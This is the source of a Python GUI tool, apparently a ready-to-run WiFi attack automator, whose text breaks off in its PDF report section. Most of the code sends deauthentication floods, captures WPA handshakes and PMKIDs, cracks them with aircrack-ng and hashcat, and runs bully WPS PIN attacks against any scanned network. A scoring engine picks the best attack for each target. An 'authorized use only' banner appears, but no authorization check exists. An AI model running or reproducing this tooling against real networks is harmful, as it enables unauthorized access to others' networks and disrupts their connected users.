#!/usr/bin/env python3
"""
WiFi Audit Automator v2.0 — GUI Edition
=========================================
Authorized Penetration Testing Tool — For use ONLY on networks you own
or have explicit permission to test.

Features:
  ✓ Modern PyQt5 GUI Dashboard (beginner-friendly)
  ✓ AI-powered attack recommendation engine
  ✓ Success probability estimation
  ✓ Professional PDF report generation (client-ready)
  ✓ Real-time scan visualization
  ✓ Automated attack workflow

Install dependencies:
    sudo apt update
    sudo apt install -y python3-pyqt5 python3-pyqt5.qtchart python3-pip \
        aircrack-ng hcxtools bully hashcat dnsmasq
    pip3 install reportlab pillow

First run on Kali/Debian/Ubuntu will also try to install missing
dependencies automatically with sudo apt-get.

Usage:
    python3 wifi_audit_automator_v2.py
"""

import os
import sys
import re
import time
import json
import math
import signal
import shlex
import threading
import subprocess
import queue
from datetime import datetime
from typing import Optional, List, Tuple, Dict, Any
from dataclasses import dataclass, field, asdict
from pathlib import Path
from enum import Enum
from collections import defaultdict

# ─── GUI Imports ────────────────────────────────────────────────────────────
try:
    from PyQt5.QtWidgets import (
        QApplication, QMainWindow, QWidget, QVBoxLayout, QHBoxLayout,
        QLabel, QPushButton, QComboBox, QTableWidget, QTableWidgetItem,
        QTabWidget, QTextEdit, QProgressBar, QGroupBox, QGridLayout,
        QSplitter, QHeaderView, QMessageBox, QFileDialog, QCheckBox,
        QSlider, QDialog, QLineEdit, QFormLayout, QFrame,
        QStatusBar, QMenuBar, QMenu, QAction, QToolBar, QProgressDialog,
        QSystemTrayIcon
    )
    from PyQt5.QtCore import (
        Qt, QThread, pyqtSignal, QTimer, QSize, QUrl
    )
    from PyQt5.QtGui import (
        QFont, QIcon, QPalette, QColor, QPixmap, QTextCursor, QTextCharFormat,
        QBrush, QPen, QPainter, QDesktopServices
    )
    HAVE_PYQT5 = True
except ImportError:
    HAVE_PYQT5 = False
    print("[!] PyQt5 not installed. Install with: sudo apt install python3-pyqt5 python3-pyqt5.qtchart")

try:
    from PyQt5.QtChart import QChart, QChartView, QBarSeries, QBarSet, \
        QBarCategoryAxis, QValueAxis, QPieSeries, QPieSlice
    HAVE_CHARTS = True
except ImportError:
    HAVE_CHARTS = False
    print("[!] QtChart not available. Install with: sudo apt install python3-pyqt5.qtchart")

try:
    from reportlab.lib.pagesizes import A4, letter
    from reportlab.lib.styles import getSampleStyleSheet, ParagraphStyle
    from reportlab.lib.units import inch, mm, cm
    from reportlab.lib.colors import HexColor, black, white, grey, red, green, orange
    from reportlab.lib import colors
    from reportlab.platypus import (
        SimpleDocTemplate, Paragraph, Spacer, Table, TableStyle,
        PageBreak, Image, ListFlowable, ListItem, KeepTogether
    )
    from reportlab.platypus.flowables import HRFlowable
    from reportlab.graphics.shapes import Drawing, Rect, String, Line
    from reportlab.graphics.charts.barcharts import VerticalBarChart
    from reportlab.graphics import renderPDF
    HAVE_REPORTLAB = True
except ImportError:
    HAVE_REPORTLAB = False
    print("[!] ReportLab not installed. Install with: pip3 install reportlab")


REQUIRED_TOOLS = {
    "aircrack-ng": "aircrack-ng",
    "airmon-ng": "aircrack-ng",
    "airodump-ng": "aircrack-ng",
    "aireplay-ng": "aircrack-ng",
    "hcxdumptool": "hcxtools",
    "hcxpcapngtool": "hcxtools",
    "hashcat": "hashcat",
    "bully": "bully",
    "hostapd": "hostapd",
    "dnsmasq": "dnsmasq",
    "iwconfig": "wireless-tools",
}

DEFAULT_SCAN_SECONDS = 15

PYTHON_APT_PACKAGES = {
    "PyQt5": "python3-pyqt5",
    "QtChart": "python3-pyqt5.qtchart",
    "ReportLab": "python3-reportlab",
    "Pillow": "python3-pil",
}


def _command_exists(command: str) -> bool:
    return subprocess.run(
        ["which", command],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    ).returncode == 0


def _install_apt_packages(packages: List[str]) -> bool:
    if not packages:
        return True
    if not _command_exists("apt-get"):
        print("[!] apt-get not found. Automatic dependency install is supported on Debian/Kali/Ubuntu.")
        return False

    packages = sorted(set(packages))
    print("[*] Missing dependencies found.")
    print("[*] Installing with apt-get:")
    print("    " + " ".join(packages))

    update = subprocess.run(["apt-get", "update"])
    if update.returncode != 0:
        print("[!] apt-get update failed.")
        return False

    install = subprocess.run(["apt-get", "install", "-y"] + packages)
    if install.returncode != 0:
        print("[!] apt-get install failed.")
        return False

    return True


def ensure_dependencies() -> bool:
    missing_apt_packages = []

    for tool, package in REQUIRED_TOOLS.items():
        if not _command_exists(tool):
            missing_apt_packages.append(package)

    if not HAVE_PYQT5:
        missing_apt_packages.append(PYTHON_APT_PACKAGES["PyQt5"])

    if not HAVE_CHARTS:
        missing_apt_packages.append(PYTHON_APT_PACKAGES["QtChart"])

    if not HAVE_REPORTLAB:
        missing_apt_packages.append(PYTHON_APT_PACKAGES["ReportLab"])

    try:
        import PIL  # noqa: F401
    except ImportError:
        missing_apt_packages.append(PYTHON_APT_PACKAGES["Pillow"])

    if not missing_apt_packages:
        return True

    return _install_apt_packages(missing_apt_packages)


def bootstrap_dependencies_before_gui() -> None:
    if __name__ != "__main__":
        return

    if not hasattr(os, "geteuid"):
        print("This tool requires Linux/Kali Linux with wireless monitor-mode support.")
        sys.exit(1)

    if os.geteuid() != 0:
        print("=" * 60)
        print("  WiFi Audit Automator v2.0")
        print("  Requires root privileges for monitor mode & packet injection")
        print("=" * 60)
        print("\n[*] Re-executing with sudo...\n")
        os.execvp("sudo", ["sudo", sys.executable] + sys.argv)

    if not ensure_dependencies():
        print("[!] Could not install all dependencies automatically.")
        print("[!] Please install the missing packages manually and run again.")
        sys.exit(1)

    if not HAVE_PYQT5 or not HAVE_CHARTS or not HAVE_REPORTLAB:
        if os.environ.get("WIFI_AUDIT_DEPS_ATTEMPTED") == "1":
            print("[!] Dependencies were installed, but Python imports are still failing.")
            print("[!] Close this terminal, open a new one, and run the script again.")
            sys.exit(1)
        print("[*] Dependencies installed. Restarting application...")
        os.environ["WIFI_AUDIT_DEPS_ATTEMPTED"] = "1"
        os.execv(sys.executable, [sys.executable] + sys.argv)


bootstrap_dependencies_before_gui()

# ─── Root Escalation ────────────────────────────────────────────────────────

def check_root_and_reexec():
    if os.geteuid() != 0:
        print("[*] This tool requires root privileges.")
        print("[*] Re-executing with sudo...\n")
        cmd = ["sudo", "python3", __file__] + sys.argv[1:]
        os.execvp("sudo", cmd)


# ─── Data Structures ────────────────────────────────────────────────────────

class AttackType(Enum):
    HANDSHAKE = "4-Way Handshake"
    PMKID = "PMKID"
    WPS = "WPS PIN"
    EVIL_TWIN = "Evil Twin (Captive Portal)"
    ALL = "All Attacks"

class RiskLevel(Enum):
    CRITICAL = "Critical"
    HIGH = "High"
    MEDIUM = "Medium"
    LOW = "Low"
    INFO = "Info"

@dataclass
class AccessPoint:
    bssid: str
    ssid: str
    channel: int
    signal: int
    encryption: str
    wps: bool = False
    clients: List[str] = field(default_factory=list)
    handshake_captured: bool = False
    pmkid_captured: bool = False
    password: Optional[str] = None
    success_probability: float = 0.0
    recommended_attack: Optional[str] = None

    def __str__(self):
        return f"[{self.bssid}] {self.ssid} | Ch {self.channel} | {self.signal}dBm | {self.encryption}"

    def risk_level(self) -> RiskLevel:
        """Determine risk level based on encryption and signal."""
        enc = self.encryption.upper()
        if "WEP" in enc:
            return RiskLevel.CRITICAL
        if "WPA3" not in enc and "WPA2" in enc:
            if self.wps:
                return RiskLevel.CRITICAL
            if self.signal > -60:
                return RiskLevel.HIGH
            return RiskLevel.MEDIUM
        if "WPA3" in enc:
            if self.wps:
                return RiskLevel.HIGH
            return RiskLevel.LOW
        if "OPN" in enc or len(self.encryption) == 0 or self.encryption == "?":
            return RiskLevel.CRITICAL
        return RiskLevel.INFO


# ─── AI Attack Recommendation Engine ────────────────────────────────────────

class AttackRecommender:
    """
    AI-powered attack selection engine.
    Analyzes AP characteristics to recommend the best attack vector
    and estimate success probability.
    """

    @staticmethod
    def recommend(ap: AccessPoint) -> Tuple[str, float, str]:
        """
        Returns (recommended_attack, success_probability, reasoning).
        """
        enc = ap.encryption.upper()
        signal = ap.signal
        has_wps = ap.wps
        has_clients = len(ap.clients) > 0

        # Scoring system for each attack
        scores = {}

        # ─── PMKID Attack Score ────────────────────────────────────────
        pmkid_score = 0
        pmkid_reasons = []

        if "WPA3" in enc or "WPA2" in enc:
            pmkid_score += 30
            pmkid_reasons.append("WPA2/WPA3 supported")

        # RSNE (Robust Security Network Element) presence - 802.11r
        # PMKID works on ~75% of modern routers
        pmkid_score += 25
        pmkid_reasons.append("~75% modern routers support PMKID")

        if signal > -65:
            pmkid_score += 20
            pmkid_reasons.append("Strong signal for capture")

        if "WPA3" in enc:
            pmkid_score += 15
            pmkid_reasons.append("Preferred for WPA3 targets")

        pmkid_score = min(pmkid_score, 90)
        scores[AttackType.PMKID] = (pmkid_score, pmkid_reasons)

        # ─── Handshake Attack Score ────────────────────────────────────
        hs_score = 0
        hs_reasons = []

        if "WPA2" in enc or "WPA" in enc:
            hs_score += 30
            hs_reasons.append("WPA/WPA2 supported")

        if has_clients:
            hs_score += 30
            hs_reasons.append(f"{len(ap.clients)} client(s) connected")
        else:
            hs_score -= 10
            hs_reasons.append("No clients detected (deauth may not work)")

        if signal > -70:
            hs_score += 15
            hs_reasons.append("Good signal for reliable capture")

        hs_score = max(0, min(hs_score, 90))
        scores[AttackType.HANDSHAKE] = (hs_score, hs_reasons)

        # ─── WPS Attack Score ──────────────────────────────────────────
        wps_score = 0
        wps_reasons = []

        if has_wps:
            wps_score += 50
            wps_reasons.append("WPS enabled")
            if signal > -60:
                wps_score += 20
                wps_reasons.append("Very strong signal for PIN cracking")
            wps_score += 15
            wps_reasons.append("Direct PIN attack possible")
        else:
            wps_score = 5
            wps_reasons.append("WPS likely disabled (low chance)")

        wps_score = min(wps_score, 85)
        scores[AttackType.WPS] = (wps_score, wps_reasons)

        # ─── Evil Twin Score ───────────────────────────────────────────
        et_score = 0
        et_reasons = []

        if signal > -75:
            et_score += 25
            et_reasons.append("Good signal for rogue AP")

        if has_clients:
            et_score += 30
            et_reasons.append(f"Can target {len(ap.clients)} client(s)")
        else:
            et_score += 10
            et_reasons.append("Passive waiting for clients")

        if "WPA2" in enc or "WPA" in enc or "OPN" in enc:
            et_score += 15
            et_reasons.append("Compatible encryption")

        et_score = min(et_score, 70)
        scores[AttackType.EVIL_TWIN] = (et_score, et_reasons)

        # ─── Select Best Attack ────────────────────────────────────────
        best_attack = max(scores.items(), key=lambda x: x[1][0])
        attack_type, (score, reasons) = best_attack

        # Apply environmental modifiers
        if "WPA3" in enc and attack_type != AttackType.PMKID:
            # WPA3 strongly prefers PMKID
            if scores[AttackType.PMKID][0] > scores.get(attack_type, (0,[]))[0] - 15:
                attack_type = AttackType.PMKID
                score = scores[AttackType.PMKID][0]
                reasons = scores[AttackType.PMKID][1]

        # Normalize probability (0-100 -> 0.0-1.0)
        probability = score / 100.0

        # Map attack type to string
        attack_names = {
            AttackType.PMKID: "PMKID Capture",
            AttackType.HANDSHAKE: "4-Way Handshake Capture",
            AttackType.WPS: "WPS PIN Attack",
            AttackType.EVIL_TWIN: "Evil Twin Captive Portal"
        }

        reasoning = f"Best attack: {attack_names[attack_type]}\n"
        reasoning += f"Confidence: {score}%\n\n"
        reasoning += "Factors considered:\n"
        for r in reasons:
            reasoning += f"  ✓ {r}\n"

        # If we're in auto mode, also suggest secondary attacks
        secondary = []
        for at, (s, r) in sorted(scores.items(), key=lambda x: x[1][0], reverse=True):
            if at != attack_type and s >= 40:
                secondary.append(attack_names[at])
        if secondary:
            reasoning += f"\nSecondary options: {', '.join(secondary)}"

        return (attack_names[attack_type], probability, reasoning)


# ─── Utility Functions ──────────────────────────────────────────────────────

def run_command(cmd: List[str], timeout: int = 30, capture_output: bool = True) -> Tuple[int, str, str]:
    try:
        proc = subprocess.Popen(
            cmd,
            stdout=subprocess.PIPE if capture_output else None,
            stderr=subprocess.PIPE if capture_output else None,
            preexec_fn=os.setsid,
        )
        stdout, stderr = proc.communicate(timeout=timeout)
        return proc.returncode, (stdout or b"").decode("utf-8", errors="replace"), (stderr or b"").decode("utf-8", errors="replace")
    except subprocess.TimeoutExpired:
        os.killpg(os.getpgid(proc.pid), signal.SIGTERM)
        return -1, "", "TIMEOUT"
    except FileNotFoundError:
        return -2, "", f"Command not found: {cmd[0]}"
    except Exception as e:
        return -3, "", str(e)


def check_dependencies(tools: List[str]) -> List[str]:
    missing = []
    for tool in tools:
        rc, _, _ = run_command(["which", tool])
        if rc != 0:
            missing.append(tool)
    return missing


def get_physical_interfaces() -> List[str]:
    rc, out, _ = run_command(["iwconfig"])
    if rc != 0:
        return []
    interfaces = []
    for line in out.splitlines():
        if "IEEE 802.11" in line:
            iface = line.split()[0]
            interfaces.append(iface)
    return interfaces


def get_wireless_mode(interface: str) -> str:
    rc, out, _ = run_command(["iwconfig", interface], timeout=5)
    if rc != 0:
        return ""
    match = re.search(r"Mode:([A-Za-z]+)", out)
    return match.group(1).lower() if match else ""


def is_monitor_interface(interface: str) -> bool:
    return interface.endswith("mon") or get_wireless_mode(interface) == "monitor"


def parse_airmon_monitor_interface(output: str, fallback: str) -> str:
    candidates = []
    for line in output.splitlines():
        for token in re.split(r"[\s()]+", line):
            token = token.strip()
            if token and re.fullmatch(r"[\w.-]+mon", token):
                candidates.append(token)
    return candidates[-1] if candidates else fallback


# ─── Worker Threads ─────────────────────────────────────────────────────────

class ScanWorker(QThread):
    """Background thread for network scanning."""
    finished = pyqtSignal(list)
    progress = pyqtSignal(str)
    error = pyqtSignal(str)

    def __init__(self, interface: str, scan_time: int = DEFAULT_SCAN_SECONDS):
        super().__init__()
        self.interface = interface
        self.scan_time = scan_time
        self._stop = False

    def stop(self):
        self._stop = True

    def run(self):
        self.progress.emit(f"Scanning networks on {self.interface}...")

        created_monitor = False
        mon_iface = self.interface

        if is_monitor_interface(self.interface):
            self.progress.emit(f"Using existing monitor interface {self.interface}")
        else:
            self.progress.emit(f"Starting monitor mode on {self.interface}")
            run_command(["airmon-ng", "check", "kill"], timeout=10)
            rc, out, err = run_command(["airmon-ng", "start", self.interface], timeout=15)
            if rc != 0:
                details = (err or out or "airmon-ng did not return details").strip()
                self.error.emit(f"Failed to start monitor mode on {self.interface}: {details}")
                return
            mon_iface = parse_airmon_monitor_interface(out, f"{self.interface}mon")
            created_monitor = True

        self.progress.emit(f"Monitor mode on {mon_iface}")

        # Run airodump
        output_file = f"/tmp/wifi_scan_{int(time.time())}"
        cmd = [
            "airodump-ng",
            "--write", output_file, "--output-format", "csv",
            "--update", "1", mon_iface
        ]
        try:
            proc = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, preexec_fn=os.setsid)
        except FileNotFoundError:
            self.error.emit("airodump-ng not found. Install aircrack-ng and try again.")
            return
        except Exception as e:
            self.error.emit(f"Could not start airodump-ng: {e}")
            return

        # Progress during scan
        for i in range(self.scan_time):
            if self._stop:
                os.killpg(os.getpgid(proc.pid), signal.SIGTERM)
                proc.wait()
                if created_monitor:
                    run_command(["airmon-ng", "stop", mon_iface], timeout=10)
                    run_command(["systemctl", "restart", "NetworkManager"], timeout=10)
                return
            self.progress.emit(f"Scanning... {i+1}/{self.scan_time}s")
            time.sleep(1)

        if proc.poll() is None:
            os.killpg(os.getpgid(proc.pid), signal.SIGTERM)
            proc.wait()

        # Parse results
        csv_file = f"{output_file}-01.csv"
        aps = []
        if os.path.exists(csv_file):
            with open(csv_file, "r", errors="replace") as f:
                content = f.read()

            # Parse access points
            in_aps = True
            in_clients = False
            for line in content.splitlines():
                line = line.strip()
                if not line:
                    in_aps = False
                    in_clients = True
                    continue
                if in_aps:
                    if line.startswith("BSSID") or line.startswith(","):
                        continue
                    parts = [p.strip() for p in line.split(",")]
                    if len(parts) >= 14:
                        bssid = parts[0].upper()
                        if bssid.count(":") != 5:
                            continue
                        try:
                            channel = int(parts[3]) if parts[3].isdigit() else 0
                        except ValueError:
                            channel = 0
                        try:
                            signal_val = int(parts[8]) if parts[8] else -100
                        except ValueError:
                            signal_val = -100
                        enc = parts[5] if len(parts) > 5 else "?"
                        ssid = parts[13].strip() if len(parts) > 13 else ""
                        wps = "WPS" in parts[11] if len(parts) > 11 else False
                        if ssid:
                            aps.append(AccessPoint(
                                bssid=bssid, ssid=ssid, channel=channel,
                                signal=signal_val, encryption=enc, wps=wps
                            ))

            # Cleanup only files from this scan run.
            for f in Path("/tmp").glob(f"{Path(output_file).name}-*"):
                try:
                    f.unlink()
                except OSError:
                    pass

        # Disable monitor mode
        if created_monitor:
            run_command(["airmon-ng", "stop", mon_iface], timeout=10)
            run_command(["systemctl", "restart", "NetworkManager"], timeout=10)

        # Sort by signal
        aps.sort(key=lambda ap: ap.signal, reverse=True)
        self.finished.emit(aps)


class AttackWorker(QThread):
    """Background thread for executing attacks."""
    progress = pyqtSignal(str)
    log_signal = pyqtSignal(str, str)  # message, level
    handshake_captured = pyqtSignal(str, str)  # bssid, filepath
    pmkid_captured = pyqtSignal(str, str)
    password_found = pyqtSignal(str, str)  # bssid, password
    finished = pyqtSignal(bool)

    def __init__(self, attack_type: str, ap: AccessPoint, interface: str, wordlist: Optional[str] = None):
        super().__init__()
        self.attack_type = attack_type
        self.ap = ap
        self.interface = interface
        self.wordlist = wordlist
        self.mon_iface = None
        self._stop = False

    def stop(self):
        self._stop = True

    def _log(self, msg: str, level: str = "INFO"):
        self.log_signal.emit(msg, level)

    def _enable_monitor(self) -> bool:
        self._log(f"Enabling monitor mode on {self.interface}...")
        run_command(["airmon-ng", "check", "kill"], timeout=10)
        rc, out, err = run_command(["airmon-ng", "start", self.interface], timeout=15)
        if rc != 0:
            self._log(f"Failed: {err}", "ERROR")
            return False

        for line in out.splitlines():
            if "monitor mode" in line or "enabled" in line:
                parts = line.split()
                for p in parts:
                    if "mon" in p:
                        self.mon_iface = p.strip().rstrip(")")
                        break
        if not self.mon_iface:
            self.mon_iface = f"{self.interface}mon"
        self._log(f"Monitor mode: {self.mon_iface}")
        return True

    def _disable_monitor(self):
        if self.mon_iface:
            run_command(["airmon-ng", "stop", self.mon_iface], timeout=10)
            run_command(["systemctl", "restart", "NetworkManager"], timeout=10)

    def _capture_handshake(self) -> bool:
        self._log(f"Capturing handshake for {self.ap.ssid}...")
        output_file = f"/tmp/hs_{self.ap.bssid.replace(':', '')}_{int(time.time())}"
        cap_file = f"{output_file}-01.cap"

        # Start airodump
        cmd = [
            "airodump-ng", "--bssid", self.ap.bssid,
            "--channel", str(self.ap.channel),
            "--write", output_file, "--output-format", "pcap",
            self.mon_iface
        ]
        dump_proc = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, preexec_fn=os.setsid)
        time.sleep(3)

        # Deauth
        self._log("Sending deauth packets...")
        for i in range(5):
            if self._stop:
                break
            run_command([
                "aireplay-ng", "--deauth", "5",
                "-a", self.ap.bssid, self.mon_iface
            ], timeout=10, capture_output=False)
            self._log(f"Deauth burst {i+1}/5")
            time.sleep(2)

        # Wait for handshake
        timeout = 45
        start = time.time()
        handshake_found = False
        while time.time() - start < timeout:
            if self._stop:
                break
            time.sleep(2)
            if os.path.exists(cap_file):
                rc, out, _ = run_command(["aircrack-ng", cap_file], timeout=15)
                if "1 handshake" in out or "WPA handshake" in out:
                    handshake_found = True
                    break

        os.killpg(os.getpgid(dump_proc.pid), signal.SIGTERM)

        if handshake_found:
            os.makedirs("captures", exist_ok=True)
            dest = f"captures/{self.ap.bssid.replace(':', '_')}_handshake.cap"
            run_command(["cp", cap_file, dest])
            self.handshake_captured.emit(self.ap.bssid, dest)
            self._log(f"✓ Handshake captured: {dest}")
            self.ap.handshake_captured = True

            # Convert to hashcat format
            hc_file = dest.replace(".cap", ".22000")
            run_command(["hcxpcapngtool", "-o", hc_file, dest], timeout=15)
            if os.path.exists(hc_file):
                self._log(f"✓ Hashcat format: {hc_file}")

            # Auto-crack if wordlist provided
            if self.wordlist:
                self._crack_handshake(dest)

            return True
        else:
            self._log("✗ Handshake not captured", "WARN")
            return False

    def _capture_pmkid(self) -> bool:
        self._log(f"Capturing PMKID for {self.ap.ssid}...")
        pcap_file = f"/tmp/pmkid_{self.ap.bssid.replace(':', '')}_{int(time.time())}.pcap"

        cmd = [
            "hcxdumptool", "-i", self.mon_iface,
            "-o", pcap_file, "-c", str(self.ap.channel),
            "--enable_status=15"
        ]
        proc = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, preexec_fn=os.setsid)
        time.sleep(20)
        os.killpg(os.getpgid(proc.pid), signal.SIGTERM)
        proc.wait()

        if os.path.exists(pcap_file) and os.path.getsize(pcap_file) > 0:
            pmkid_file = f"/tmp/pmkid_{self.ap.bssid.replace(':', '')}.pmkid"
            rc, out, _ = run_command(["hcxpcapngtool", "-o", pmkid_file, pcap_file], timeout=15)
            if os.path.exists(pmkid_file) and os.path.getsize(pmkid_file) > 0:
                os.makedirs("captures", exist_ok=True)
                dest = f"captures/{self.ap.bssid.replace(':', '_')}_pmkid.22000"
                run_command(["mv", pmkid_file, dest])
                self.pmkid_captured.emit(self.ap.bssid, dest)
                self._log(f"✓ PMKID captured: {dest}")
                self.ap.pmkid_captured = True

                if self.wordlist:
                    self._crack_pmkid(dest)

                os.remove(pcap_file)
                return True

        self._log("✗ PMKID not captured", "WARN")
        if os.path.exists(pcap_file):
            os.remove(pcap_file)
        return False

    def _crack_handshake(self, cap_file: str) -> bool:
        if not self.wordlist or not os.path.exists(self.wordlist):
            return False
        self._log(f"Cracking handshake with {self.wordlist}...")
        rc, out, err = run_command(["aircrack-ng", "-w", self.wordlist, cap_file], timeout=600)
        for line in out.splitlines():
            if "KEY FOUND" in line or "key found" in line.lower():
                m = re.search(r'\[ ([\w!@#$%^&*()+\-=\[\]{}|;:,.<>?/~]+) \]', line)
                if m:
                    pw = m.group(1)
                    self.password_found.emit(self.ap.bssid, pw)
                    self._log(f"✓ PASSWORD: {pw}")
                    self.ap.password = pw
                    return True
        self._log("Password not in wordlist", "WARN")
        return False

    def _crack_pmkid(self, pmkid_file: str) -> bool:
        if not self.wordlist or not os.path.exists(self.wordlist):
            return False
        self._log(f"Cracking PMKID with hashcat...")
        potfile = "/tmp/hashcat_wifi.potfile"
        cmd = [
            "hashcat", "-m", "22000", "-a", "0",
            "--potfile-path", potfile,
            "-o", "/tmp/hashcat_cracked.txt",
            pmkid_file, self.wordlist, "--force"
        ]
        rc, out, err = run_command(cmd, timeout=600)
        if os.path.exists(potfile):
            with open(potfile, "r") as f:
                for line in f:
                    parts = line.strip().split(":")
                    if len(parts) >= 5:
                        pw = parts[4]
                        self.password_found.emit(self.ap.bssid, pw)
                        self._log(f"✓ PASSWORD: {pw}")
                        self.ap.password = pw
                        return True
        self._log("Password not in wordlist", "WARN")
        return False

    def _wps_attack(self) -> bool:
        self._log(f"Starting WPS attack on {self.ap.ssid}...")
        cmd = [
            "bully", "--bssid", self.ap.bssid,
            "--channel", str(self.ap.channel),
            "--timeout", "10", "--pixiewps",
            self.mon_iface
        ]
        rc, out, err = run_command(cmd, timeout=120, capture_output=True)
        for line in out.splitlines():
            if "password" in line.lower() or "key" in line.lower():
                m = re.search(r'["\']?([\w!@#$%^&*()+\-=\[\]{}|;:,.<>?/~]+)["\']?', line)
                if m:
                    pw = m.group(1)
                    self.password_found.emit(self.ap.bssid, pw)
                    self._log(f"✓ WPS PASSWORD: {pw}")
                    self.ap.password = pw
                    return True
        self._log("✗ WPS attack failed", "WARN")
        return False

    def run(self):
        if self._stop:
            self.finished.emit(False)
            return

        if not self._enable_monitor():
            self.finished.emit(False)
            return

        success = False
        stopped = False
        try:
            if self.attack_type == "PMKID Capture" or self.attack_type == "All Attacks":
                if self._capture_pmkid():
                    success = True
                    if self._stop:
                        stopped = True

            if not stopped and (self.attack_type == "4-Way Handshake Capture" or self.attack_type == "All Attacks"):
                if not self.ap.pmkid_captured and self._capture_handshake():
                    success = True
                    if self._stop:
                        stopped = True

            if not stopped and (self.attack_type == "WPS PIN Attack" or self.attack_type == "All Attacks"):
                if (self.ap.wps or "WPS" in self.ap.encryption) and self._wps_attack():
                    success = True

        except Exception as e:
            self._log(f"Error: {str(e)}", "ERROR")
        finally:
            self._disable_monitor()

        self.finished.emit(success)


# ─── PDF Report Generator ───────────────────────────────────────────────────

class PDFReportGenerator:
    """Generate professional PDF penetration testing reports."""

    @staticmethod
    def generate(aps: List[AccessPoint], output_path: str = "wifi_audit_report.pdf"):
        if not HAVE_REPORTLAB:
            return None

        doc = SimpleDocTemplate(
            output_path,
            pagesize=A4,
            rightMargin=2*cm, leftMargin=2*cm,
            topMargin=2*cm, bottomMargin=2*cm
        )

        styles = getSampleStyleSheet()
        title_style = ParagraphStyle(
            'CustomTitle', parent=styles['Title'],
            fontSize=24, spaceAfter=20, textColor=HexColor('#1a1a2e')
        )
        heading_style = ParagraphStyle(
            'CustomHeading', parent=styles['Heading2'],
            fontSize=16, spaceAfter=10, textColor=HexColor('#16213e')
        )
        subheading_style = ParagraphStyle(
            'SubHeading', parent=styles['Heading3'],
            fontSize=12, spaceAfter=8, textColor=HexColor('#0f3460')
        )
        normal_style = ParagraphStyle(
            'CustomNormal', parent=styles['Normal'],
            fontSize=10, spaceAfter=6, leading=14
        )
        risk_critical = ParagraphStyle(
            'RiskCritical', parent=normal_style,
            textColor=HexColor('#e94560'), fontSize=12, bold=True
        )
        risk_high = ParagraphStyle(
            'RiskHigh', parent=normal_style,
            textColor=HexColor('#ff6b35'), fontSize=11, bold=True
        )

        story = []
        now = datetime.now()

        # ── Title Page ──────────────────────────────────────────────────
        story.append(Spacer(1, 5*cm))
        story.append(Paragraph("WiFi Security Audit Report", title_style))
        story.append(Spacer(1, 1*cm))
        story.append(HRFlowable(width="100%", thickness=2, color=HexColor('#e94560')))
        story.append(Spacer(1, 1*cm))
        story.append(Paragraph(f"Assessment Date: {now.strftime('%B %d, %Y')}", normal_style))
        story.append(Paragraph(f"Assessment Time: {now.strftime('%H:%M:%S')}", normal_style))
        story.append(Paragraph(f"Tool: WiFi Audit Automator v2.0", normal_style))
        story.append(Spacer(1, 2*cm))
        story.append(Paragraph("Classification: Confidential", normal_style))
        story.append(Paragraph("Authorized Penetration Test", normal_style))
        story.append(PageBreak())

        # ── Executive Summary ───────────────────────────────────────────
        story.append(Paragraph("1. Executive Summary", heading_style))
        story.append(HRFlowable(width="100%", thickness=1, color=HexColor('#16213e')))
        story.append(Spacer(1, 0.3*cm))

        total = len(aps)
        critical = sum(1 for ap in aps if ap.risk_level() == RiskLevel.CRITICAL)
        high = sum(1 for ap in aps if ap.risk_level() == RiskLevel.HIGH)
        medium = sum(1 for ap in aps if ap.risk_level() == RiskLevel.MEDIUM)
        low = sum(1 for ap in aps if ap.risk_level() == RiskLevel.LOW)
        cracked = sum(1 for ap in aps if ap.password)
        wpa3 = sum(1 for ap in aps if "WPA3" in ap.encryption.upper())
        wep = sum(1 for ap in aps if "WEP" in ap.encryption.upper())

        story.append(Paragraph(
            f"A wireless security assessment was conducted on {now.strftime('%B %d, %Y')}. "
            f"A total of <b>{total}</b> wireless access points were discovered. "
            f"<b>{critical}</b> critical, <b>{high}</b> high, <b>{medium}</b> medium, "
            f"and <b>{low}</b> low severity findings were identified.",
            normal_style
        ))

        if cracked > 0:
            story.append(Paragraph(
                f"<font color='#e94560'><b>⚠ {cracked} network(s) were compromised</b></font> — "
                f"password(s) recovered during testing.",
                risk_critical
            ))

        story.append(Spacer(1, 0.5*cm))

        # Risk summary table
        risk_data = [
            ["Risk Level", "Count", "Percentage"],
            ["Critical", str(critical), f"{critical/total*100:.1f}%" if total > 0 else "0%"],
            ["High", str(high), f"{high/total*100:.1f}%" if total > 0 else "0%"],
            ["Medium", str(medium), f"{medium/total*100:.1f}%" if total > 0 else "0%"],
            ["Low", str(low), f"{low/total*100:.1f}%" if total > 0 else "0%"],
            ["Total", str(total), "100%"],
        ]
        t = Table(risk_data, colWidths=[4*cm, 3*cm, 3*cm])
        t.setStyle(TableStyle([
            ('BACKGROUND', (0, 0), (-1, 0), HexColor('#16213e')),
            ('TEXTCOLOR', (0, 0), (-1, 0), white),
            ('ALIGN', (0, 0), (-1, -1), 'CENTER'),
            ('FONTNAME', (0, 0), (-1, 0), 'Helvetica-Bold'),
            ('FONTSIZE', (0, 0), (-1, -1), 10),
            ('BOTTOMPADDING', (0, 0), (-1, 0), 12),
            ('BACKGROUND', (0, 1), (0, 1), HexColor('#ffe0e0')),
            ('BACKGROUND', (0, 2), (0, 2), HexColor('#ffd4b8')),
            ('BACKGROUND', (0, 3), (0, 3), HexColor('#fff3cd')),
            ('BACKGROUND', (0, 4), (0, 4), HexColor('#d4edda')),
            ('GRID', (0, 0), (-1, -1), 0.5, HexColor('#cccccc')),
        ]))
        story.append(t)

        story.append(Spacer(1, 0.5*cm))

        if wep > 0:
            story.append(Paragraph(f"⚠ <b>{wep}</b> network(s) using deprecated WEP encryption — easily cracked.", risk_high))

        story.append(PageBreak())

        # ── Methodology ─────────────────────────────────────────────────
        story.append(Paragraph("2. Methodology", heading_style))
        story.append(HRFlowable(width="100%", thickness=1, color=HexColor('#16213e')))
        story.append(Spacer(1, 0.3*cm))

        methodology_text = """
        The assessment followed a structured wireless penetration testing methodology:
        <br/><br/>
        <b>Phase 1: Reconnaissance</b> — Passive scanning to discover wireless networks, 
        their encryption types, signal strengths, and connected clients.
        <br/><br/>
        <b>Phase 2: Attack Selection</b> — AI-driven analysis to determine the most 
        effective attack vector for each target based on signal strength, encryption type, 
        WPS status, and client count.
        <br/><br/>
        <b>Phase 3: Exploitation</b> — Active attacks including:
        <br/>
        &nbsp;&nbsp;• 4-Way Handshake Capture (deauthentication attack)<br/>
